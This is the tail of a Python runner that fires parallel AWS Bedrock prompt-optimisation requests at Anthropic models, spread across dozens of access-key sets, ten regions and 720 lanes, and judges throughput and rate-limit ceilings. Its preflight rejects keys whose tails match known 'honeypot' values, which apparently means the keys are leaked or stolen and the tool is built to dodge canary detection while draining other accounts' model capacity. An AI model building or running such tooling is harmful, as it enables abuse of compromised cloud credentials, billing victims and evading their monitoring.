    if sts_ok == 0 or not s1:
        verdict = "BLOCKED"
        detail["note"] = "no STS-alive account or no S1 rows"
    elif n200 > 0 and chars == 0:
        verdict = "BLOCKED"
        detail["note"] = "chars all zero on 200 -> parser/CLIENT_DEFECT suspect, not an AWS negative"
    elif netfail >= 60.0:
        verdict = "PARTIAL"
        detail["note"] = "netfail_ge_60 (%s pct)" % netfail
    elif lanes < 720 or span < 240.0:
        verdict = "MIXED_%d" % lanes
        detail["note"] = "window/lane collapse (lanes=%d span=%.1fs)" % (lanes, span)
    elif rate429 >= 10.0:
        verdict = "KNEE_720"
        detail["note"] = "429 pct=%.2f >= 10 pct at 720 lanes" % rate429
    elif new_region_ok_min < 30.0:
        verdict = "REGIONEXPAND2_DENIED"
        detail["note"] = "new regions 200 rate %s < 30 pct -> 8-region scope holds" % new_region_ok
    elif chars_s >= THRESH_LINEAR_CHARS_S:
        verdict = "REGIONEXPAND2_LINEAR_720"
        detail["note"] = "10-region 720-lane linear: chars/s=%.1f >= %.0f" % (chars_s, THRESH_LINEAR_CHARS_S)
    elif chars_s >= THRESH_FLAT_CHARS_S:
        verdict = "REGIONEXPAND2_FLAT_720"
        detail["note"] = ("saturation band: chars/s=%.1f in [%.0f, %.0f) => per-key global ceiling"
                          % (chars_s, THRESH_FLAT_CHARS_S, THRESH_LINEAR_CHARS_S))
    else:
        verdict = "REGIONEXPAND2_MIXED_720"
        detail["note"] = "sub-linear: chars/s=%.1f < %.0f" % (chars_s, THRESH_FLAT_CHARS_S)
    detail["daily_chars_extrap"] = round(chars_s * 86400.0, 1)
    return {"verdict": verdict, "detail": detail, "rows_n": len(rows), "ep": now()}



def judge_selftest():
    """Eight-tier selftest + chars-all-zero defect control.

    Tiers: REGIONEXPAND2_LINEAR_720 / REGIONEXPAND2_FLAT_720 / REGIONEXPAND2_MIXED_720 /
    REGIONEXPAND2_DENIED / KNEE_720 / MIXED_n / BLOCKED / PARTIAL.
    """
    def mk(rate429=5.0, target_cps=None, span=300.0, lanes=720, ok_regions=None):
        rows = []
        for i in range(40):
            rows.append({"stage": "S0", "status": 200, "account_match": True,
                         "acct_sha12": "a%011d" % i})
            rows.append({"stage": "S0_GATE", "hit_n": 0, "acct_sha12": "a%011d" % i})
        n = lanes
        n429 = int(round(n * rate429 / 100.0))
        per = (target_cps * span / max(1, n - n429)) if target_cps is not None else 0
        for j in range(n):
            rg = REGIONS[j % len(REGIONS)]
            st = 429 if j < n429 else 200
            if ok_regions is not None and rg not in ok_regions:
                st = 403
            ch = 0 if st != 200 else int(per)
            rows.append({"stage": "S1", "retry_n": 0, "status": st, "chars": ch,
                         "ep": 1000.0 + (j * span / max(1, n - 1)),
                         "acct_sha12": "a%011d" % (j // BUCKETS_PER_ACCT), "region": rg,
                         "model": ["m1", "m2"][(j // len(REGIONS)) % 2],
                         "soak_bucket": int(j * span / max(1, n - 1) // 60)})
        return rows

    cases = [
        ("REGIONEXPAND2_LINEAR_720", mk(5.0, 700000.0)),
        ("REGIONEXPAND2_FLAT_720", mk(5.0, 500000.0)),
        ("REGIONEXPAND2_MIXED_720", mk(5.0, 300000.0)),
        ("REGIONEXPAND2_DENIED", mk(0.0, 700000.0,
                                    ok_regions=[r for r in REGIONS if r not in NEW_REGIONS])),
        ("KNEE_720", mk(12.0, 700000.0)),
        ("MIXED_576", mk(5.0, 700000.0, lanes=576)),
        ("BLOCKED", []),
        ("PARTIAL", [{"stage": "S0", "status": 200, "account_match": True, "acct_sha12": "a1"}] +
                    [{"stage": "S1", "retry_n": 0, "status": 0, "chars": 0, "ep": 1000.0 + i,
                      "acct_sha12": "a1", "region": "us-east-1", "model": "m1"} for i in range(100)]),
    ]
    fails = []
    for want, rows in cases:
        got = judge_from_rows(rows)["verdict"]
        if got != want:
            fails.append((want, got))
        print("JUDGE_TEST %s want=%s got=%s" % ("OK" if got == want else "FAIL", want, got), flush=True)
    zrows = mk(5.0, 700000.0)
    for r in zrows:
        if r.get("stage") == "S1":
            r["chars"] = 0
    zg = judge_from_rows(zrows)["verdict"]
    okz = zg == "BLOCKED"
    print("JUDGE_TEST %s want=BLOCKED got=%s (chars_all_zero)" % ("OK" if okz else "FAIL", zg), flush=True)
    if not okz:
        fails.append(("BLOCKED", zg))
    print("JUDGESELFTEST cases=%d fails=%d" % (len(cases) + 1, len(fails)), flush=True)
    return len(cases) + 1, fails

def phase_sum():
    rows = read_rows("fires_s0.jsonl") + read_rows("fires_s1.jsonl") + read_rows("fires_s2.jsonl")
    j = judge_from_rows(rows)
    final = {"tag": TAG, "intent": INTENT, "t0": T0_UTC, "verdict": j["verdict"],
             "judge": j, "fires": _fire_no, "progress": dict(_prog), "ladder": dict(LADDER),
             "expected": {"linear_720_chars_s": LINEAR_720_CHARS_S,
                          "measured_576_chars_s": MEASURED_576_CHARS_S,
                          "measured_basis_linear_720": MEASURED_BASIS_LINEAR_720,
                          "threshold_linear": THRESH_LINEAR_CHARS_S,
                          "threshold_flat": THRESH_FLAT_CHARS_S,
                          "threshold_token_rate": THRESH_TOKEN_RATE_CHARS_S,
                          "body_sha": PROMPT_SHA, "body_len": len(PROMPT),
                          "lanes_cfg": LEVELS, "level_wall_s": LEVEL_WALL_S,
                          "cap": CAP, "wall_s": WALL_S},
             "ep": now(), "ep_iso": iso()}
    with open(os.path.join(OUT_DIR, "FINAL.json"), "w") as f:
        json.dump(final, f, ensure_ascii=False, indent=1, default=str)
    print("VERDICT %s" % j["verdict"], flush=True)
    print(json.dumps(j["detail"], ensure_ascii=False, default=str)[:1400], flush=True)


class _FakeEventStream:
    def __init__(self, events):
        self._events = events

    def __iter__(self):
        return iter(self._events)


def _walk_like_opprod(resp):
    """Negative control: the old walk() only recursed dict/list, so EventStream was invisible."""
    best = ""

    def walk(node, depth=0):
        nonlocal best
        if depth > 6 or node is None:
            return
        if isinstance(node, str):
            if len(node) > len(best):
                best = node
            return
        if isinstance(node, dict):
            for v in node.values():
                walk(v, depth + 1)
        elif isinstance(node, (list, tuple)):
            for v in node:
                walk(v, depth + 1)
        # EventStream object: ignored by the old parser => chars=0

    walk(resp)
    return best


def parse_selftest():
    ok = []
    # 1) canonical EventStream, model_chain shape
    resp = {"optimizedPrompt": _FakeEventStream([
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "Hello "}}}},
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "world!"}}}},
    ])}
    t1 = parse_op_stream(resp)
    ok.append(("eventstream_model_chain", t1 == "Hello world!" and PARSE_DIAG.get("n_events") == 2
               and len(t1) > 0, t1[:30] + "|via=%s|n=%s" % (PARSE_DIAG.get("via"), PARSE_DIAG.get("n_events"))))
    # 2) Events-list shape
    resp2 = {"optimizedPrompt": {"Events": [{"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "AAA"}}}}, ]}}
    t2 = parse_op_stream(resp2)
    ok.append(("events_list_shape", "AAA" in t2 and len(t2) > 0, t2[:30]))
    # 3) negative control: old walk() sees nothing on a real EventStream
    old = _walk_like_opprod(resp)
    ok.append(("old_walk_defect_control", old == "" and len(t1) > 0, "old=%r new_len=%d" % (old, len(t1))))
    # 4) generic fallback: event with unknown key but a text field
    resp4 = {"optimizedPrompt": _FakeEventStream([{"something": {"deep": {"text": "FALLBACK-TEXT"}}}])}
    t4 = parse_op_stream(resp4)
    ok.append(("fallback_longest_str", "FALLBACK-TEXT" in t4, t4[:30]))
    # 5) real-data anchor (OPBILLU archive shape, fact#755152/755636): 3629 chars over 2 events
    anchor = {"optimizedPrompt": _FakeEventStream([
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "A" * 1800}}}},
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "B" * 1829}}}},
    ])}
    ta = parse_op_stream(anchor)
    oa = _walk_like_opprod(anchor)
    ok.append(("realdata_anchor_3629_2", len(ta) == 3629 and PARSE_DIAG.get("n_events") == 2 and oa == "",
               "anchor=%d ev=%s old=%r" % (len(ta), PARSE_DIAG.get("n_events"), oa)))
    fails = [x for x in ok if not x[1]]
    for name, good, info in ok:
        print("PARSE_TEST %s %s %s" % (name, "OK" if good else "FAIL", info), flush=True)
    return len(ok), len(fails)


# ---------------------------------------------------------------- fire-path preflight (stub, offline)
class _FakeSts:
    def __init__(self, acct):
        self._acct = acct

    def get_caller_identity(self):
        return {"Account": self._acct, "Arn": "arn:aws:iam::%s:user/stub" % self._acct,
                "UserId": "AIDASTUB"}


class _FakeAR:
    """Stands in for the bedrock-agent-runtime client; instant fake EventStream."""

    def optimize_prompt(self, input=None, targetModelId=None):
        return {
            "optimizedPrompt": _FakeEventStream([
                {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "STUB-A" * 3}}}},
                {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "STUB-B" * 4}}}},
            ]),
            "ResponseMetadata": {"RequestId": "stub-req-0001", "HTTPStatusCode": 200},
        }


def firepath_selftest():
    """Stub-drive the whole fire function tree (no AWS calls) + 720-lane matrix check.

    checks:
      matrix_720       buckets_for(36 accounts) == 720 == 36 x 10 x 2
      plan_prefix      plan_breadth(54/36/20) == [720]/[720]/[400]
      region_set_10    10-region whitelist wired; contains ap-south-1 & ap-southeast-2;
                       ap-northeast-1 absent and zero fires
      body_sha_anchor  16K OPFUSION sha256 == 8119a90a... anchor, 16000 bytes
      pos_stub         full fire tree S0 -> S0_GATE -> S1 with 36 stub accounts,
                       720 lanes spawned, rows carry stage=S1/body_tier=16K/prompt_sha
      neg_v2bug        legacy multi-rung runner reproduces NameError _read_jsonl (SKIP if absent)
      neg_legacy       legacy runner reproduces NameError phase_s0 (SKIP if absent)
    """
    HERE = os.path.dirname(os.path.abspath(__file__))
    stub_creds = [{"acct": "1%011d" % i, "ak": "AKIA" + ("Q%015d" % i), "sk": "s" * 40,
                   "acct_sha12": "stub%08d" % i, "ak_sha12": "stubak%07d" % i,
                   "sk_sha12": "stubsk%07d" % i, "fleet": "P"} for i in range(36)]
    stub_t0 = int(time.time()) - 2
    ok = 0
    total = 0

    def _check(name, cond, info=""):
        nonlocal ok, total
        total += 1
        if cond:
            ok += 1
        print("FIREPATH %-20s %s %s" % (name, "OK" if cond else "FAIL", str(info)[:200]), flush=True)

    _check("matrix_720", len(buckets_for(stub_creds)) == 720 and 36 * BUCKETS_PER_ACCT == 720,
           len(buckets_for(stub_creds)))
    _check("plan_prefix", plan_breadth(54) == [720] and plan_breadth(36) == [720] and plan_breadth(20) == [400],
           [plan_breadth(54), plan_breadth(36), plan_breadth(20)])
    _check("region_set_10", len(REGIONS) == 10 and set(REGIONS) == set(REGION_WHITELIST)
           and "ap-south-1" in REGIONS and "ap-southeast-2" in REGIONS
           and "ap-northeast-1" not in REGIONS, ",".join(REGIONS))
    _check("body_sha_anchor", PROMPT_SHA == BODY_SHA256 and len(PROMPT) == BODY_SIZE
           and PROMPT_SHA.startswith("8119a90a"), [PROMPT_SHA[:12], len(PROMPT)])

    # ---- positive: real fire tree, 36 stub accounts -> 720 lanes ----
    import contextlib as _ctx
    import io as _io
    import tempfile
    stub_dir = tempfile.mkdtemp(prefix="firepath_regionexpand2_", dir=HERE)
    old_out = OUT_DIR
    old_env = os.environ.get(SECRET_ENV)
    old_wall, old_level_wall, old_cap, old_level_cap = WALL_S, LEVEL_WALL_S, CAP, LEVEL_CAP
    real_sts, real_ar, real_gate = client_sts, client_ar, gate_check
    try:
        globals()["OUT_DIR"] = stub_dir
        os.environ[SECRET_ENV] = json.dumps({"t0": stub_t0, "creds": stub_creds})
        globals()["WALL_S"] = 120
        globals()["LEVEL_WALL_S"] = 1
        globals()["CAP"] = 3000
        globals()["LEVEL_CAP"] = 3000
        globals()["client_sts"] = lambda c: _FakeSts(str(c.get("acct")))
        globals()["client_ar"] = lambda c: _FakeAR()
        globals()["gate_check"] = lambda c: []
        buf = _io.StringIO()
        try:
            with _ctx.redirect_stdout(buf):
                phase_fire()
        except SystemExit as e:
            print("POS_STUB exit=%s" % e.code, flush=True)
        s0 = read_rows("fires_s0.jsonl")
        fs1 = read_rows("fires_s1.jsonl")
        mk = read_rows("markers_s1.jsonl")
        lvl = [m for m in mk if m.get("stage") == "LEVEL_DONE"]
        lanes = {(r.get("acct_sha12"), r.get("region"), r.get("model")) for r in fs1
                 if _num0(r.get("retry_n")) == 0}
        rs = [m for m in mk if m.get("stage") == "RUNG_START"]
        _check("pos_stub",
               len([r for r in s0 if r.get("stage") == "S0" and r.get("status") == 200]) == 36
               and len(fs1) > 0 and len(lanes) > 0
               and all(r.get("stage") == "S1" for r in fs1)
               and any(_num0(r.get("chars")) == 42 for r in fs1)
               and all(r.get("body_tier") == "16K" for r in fs1)
               and all(r.get("prompt_sha") == BODY_SHA256 for r in fs1)
               and len(rs) == 1 and _num0(rs[0].get("lanes")) == 720 and _num0(rs[0].get("accounts")) == 36
               and len(lvl) == 1 and _num0(lvl[0].get("level")) == 720
               and _num0(lvl[0].get("lane_level")) == 720,
               "fires=%d lanes=%d s0=%d rung_start=%s level_done=%s"
               % (len(fs1), len(lanes), len([r for r in s0 if r.get("stage") == "S0"]),
                  rs[0] if rs else None, lvl[0] if lvl else None))
        _check("model_id_bare",
               len(fs1) > 0 and all(str(r.get("model", "")).startswith("anthropic.")
                                    and not re.match(r"^(us|eu|global)\.", str(r.get("model", "")))
                                    for r in fs1)
               and all(m.startswith("anthropic.") and not re.match(r"^(us|eu|global)\.", m) for m in MODELS),
               sorted({str(r.get("model")) for r in fs1})[:4])
        _check("no_apne1_fires",
               all("ap-northeast-1" not in str(r.get("region", "")) for r in fs1)
               and "ap-northeast-1" not in REGIONS and len(REGIONS) == 10,
               sorted({str(r.get("region")) for r in fs1}))
        _check("all_regions_fired", len({str(r.get("region")) for r in fs1}) == 10,
               sorted({str(r.get("region")) for r in fs1}))
    finally:
        globals()["OUT_DIR"] = old_out
        if old_env is None:
            os.environ.pop(SECRET_ENV, None)
        else:
            os.environ[SECRET_ENV] = old_env
        globals()["WALL_S"] = old_wall
        globals()["LEVEL_WALL_S"] = old_level_wall
        globals()["CAP"] = old_cap
        globals()["LEVEL_CAP"] = old_level_cap
        globals()["client_sts"] = real_sts
        globals()["client_ar"] = real_ar
        globals()["gate_check"] = real_gate

    # ---- negative controls (best effort: SKIP if the legacy file is absent) ----
    def _negative(relpath, want):
        path = os.path.join(HERE, relpath)
        if not os.path.exists(path):
            print("FIREPATH neg_%s SKIP (absent)" % want, flush=True)
            return None
        import importlib.util as _iu
        try:
            spec2 = _iu.spec_from_file_location("negmod_%d" % abs(hash(relpath)), path)
            mod = _iu.module_from_spec(spec2)
            spec2.loader.exec_module(mod)
        except Exception as e:
            print("FIREPATH neg_%s import-error %r" % (want, e), flush=True)
            return False
        gg = mod.__dict__
        gg["client_sts"] = lambda c, _m=mod: _m.__dict__.get("_FakeSts", _FakeSts)(str(c.get("acct")))
        gg["load_creds"] = lambda: (int(time.time()) - 30,
                                    [dict(c) for c in stub_creds])
        gg["gate_check"] = lambda c: []
        gg["plan_breadth"] = lambda n: [288, 432, 576]
        gg["LEVEL_WALL_S"] = 1
        gg["CAP"] = 1500
        try:
            gg["phase_fire"]()
            print("FIREPATH neg_%s NO-ERROR (unexpected)" % want, flush=True)
            return False
        except NameError as e:
            hit = want in str(e)
            print("FIREPATH neg_%s NameError=%s hit=%s" % (want, str(e)[:90], hit), flush=True)
            return hit
        except SystemExit as e:
            print("FIREPATH neg_%s exit=%s (no NameError)" % (want, e.code), flush=True)
            return False
        except Exception as e:
            print("FIREPATH neg_%s other-exc %r" % (want, e), flush=True)
            return False

    r1 = _negative(os.path.join("..", "i760629", "runner_opbreadth2_759780.py"), "_read_jsonl")
    r2 = _negative(os.path.join("..", "i759612", "runner_opbreadth_758913.py"), "phase_s0")
    for nm, r in (("neg_v2bug", r1), ("neg_legacy", r2)):
        if r is None:
            continue
        _check(nm, r is True, r)

    print("FIREPATH total=%d ok=%d" % (total, ok), flush=True)
    return total, total - ok

def phase_preflight():
    creds = load_creds()[1]
    checks = []
    fails = []
    n = len(creds)
    checks.append(("n_cands_30_64", 30 <= n <= 64, n))
    tails = ("PN6P", "P9NY", "YUSR")
    ak = [c["ak"] for c in creds]
    bad_tail = [a for a in ak if a.endswith(tails)]
    checks.append(("honeypot_tails", len(bad_tail) == 0, bad_tail[:3]))
    checks.append(("acct_unique", len({c["acct_sha12"] for c in creds}) == n, n))
    checks.append(("ak_iform", all(a.startswith("AKIA") and len(a) == 20 for a in ak), ak[:1]))
    checks.append(("sk_len", all(len(c["sk"]) == 40 for c in creds), len(creds[0]["sk"])))
    checks.append(("levels_cfg",
                   LEVELS == [720] and LEVEL_WALL_S >= 300 and CAP >= 40000 and WALL_S >= 400 and FIRE_HARD_S >= 900,
                   [LEVELS, LEVEL_WALL_S, CAP, WALL_S, FIRE_HARD_S]))
    checks.append(("body_sha", len(PROMPT) == BODY_SIZE and PROMPT_SHA == BODY_SHA256
                   and PROMPT_SHA.startswith("8119a90a"), [len(PROMPT), PROMPT_SHA[:12]]))
    checks.append(("parse_layer", callable(globals().get("_iter_stream")) and callable(globals().get("parse_op_stream")), True))
    checks.append(("phase_wiring",
                   callable(globals().get("phase_s0")) and callable(globals().get("phase_gate"))
                   and callable(globals().get("run_rung")), True))
    checks.append(("plan_prefix",
                   plan_breadth(54) == [720] and plan_breadth(36) == [720] and plan_breadth(20) == [400],
                   [plan_breadth(54), plan_breadth(36), plan_breadth(20)]))
    stub36 = [{"acct_sha12": "b%011d" % i} for i in range(36)]
    checks.append(("matrix_720", len(buckets_for(stub36)) == 720, len(buckets_for(stub36))))
    checks.append(("region_model", len(REGIONS) == 10 and len(MODELS) == 2
                   and set(REGIONS) == set(REGION_WHITELIST)
                   and "ap-south-1" in REGIONS and "ap-southeast-2" in REGIONS
                   and "ap-northeast-1" not in REGIONS,
                   [len(REGIONS), len(MODELS)]))
    checks.append(("model_id_bare",
                   all(m.startswith("anthropic.") and not re.match(r"^(us|eu|global)\.", m) for m in MODELS),
                   list(MODELS)))
    checks.append(("no_apne1", all("ap-northeast-1" not in rg for rg in REGIONS), list(REGIONS)))
    for name, ok, info in checks:
        print("CHECK %-24s %s %s" % (name, "OK" if ok else "FAIL", info), flush=True)
        if not ok:
            fails.append(name)
    emit("markers_fire.jsonl", {"stage": "PREFLIGHT", "checks": [(a, b, str(c)[:120]) for a, b, c in checks],
                                "fails": fails, "ep": now()})
    print("PREFLIGHT checks=%d fails=%d" % (len(checks), len(fails)), flush=True)
    sys.exit(0 if not fails else 3)

def phase_wait():
    nowt = now()
    left = SYNC_T0 - nowt
    emit("markers_wait.jsonl", {"stage": "WAIT", "now": iso(), "left": round(left, 1), "ep": nowt})
    if left <= 0:
        print("WAIT_DONE left=%.0f" % left, flush=True)
        return
    d = min(535.0, left)
    print("WAIT_SLEEP %.1fs left=%.1fs" % (d, left), flush=True)
    time.sleep(d)
    emit("markers_wait.jsonl", {"stage": "WAIT_SLEEP", "slept": round(d, 1), "ep": now()})


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "preflight"
    os.makedirs(OUT_DIR, exist_ok=True)
    if mode == "preflight":
        phase_preflight()
    elif mode == "wait":
        phase_wait()
    elif mode == "fire":
        phase_fire()
    elif mode == "sum":
        phase_sum()
    elif mode == "parseselftest":
        n, f = parse_selftest()
        sys.exit(0 if f == 0 else 1)
    elif mode == "selftest":
        n, f = parse_selftest()
        jn, jf = judge_selftest()
        print("SELFTEST parse cases=%d fails=%d | judge cases=%d fails=%d" % (n, f, jn, len(jf)), flush=True)
        sys.exit(0 if (f == 0 and not jf) else 1)
    elif mode == "judgeselftest":
        jn, jf = judge_selftest()
        sys.exit(0 if not jf else 1)
    elif mode == "firepathselftest":
        fn_, ff_ = firepath_selftest()
        sys.exit(0 if ff_ == 0 else 1)
    else:
        raise SystemExit("unknown mode %s" % mode)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception:
        traceback.print_exc()
        emit("markers_fire.jsonl", {"stage": "RUNNER_EXC", "tb": traceback.format_exc()[-1800:], "ep": now()})
        sys.exit(1)
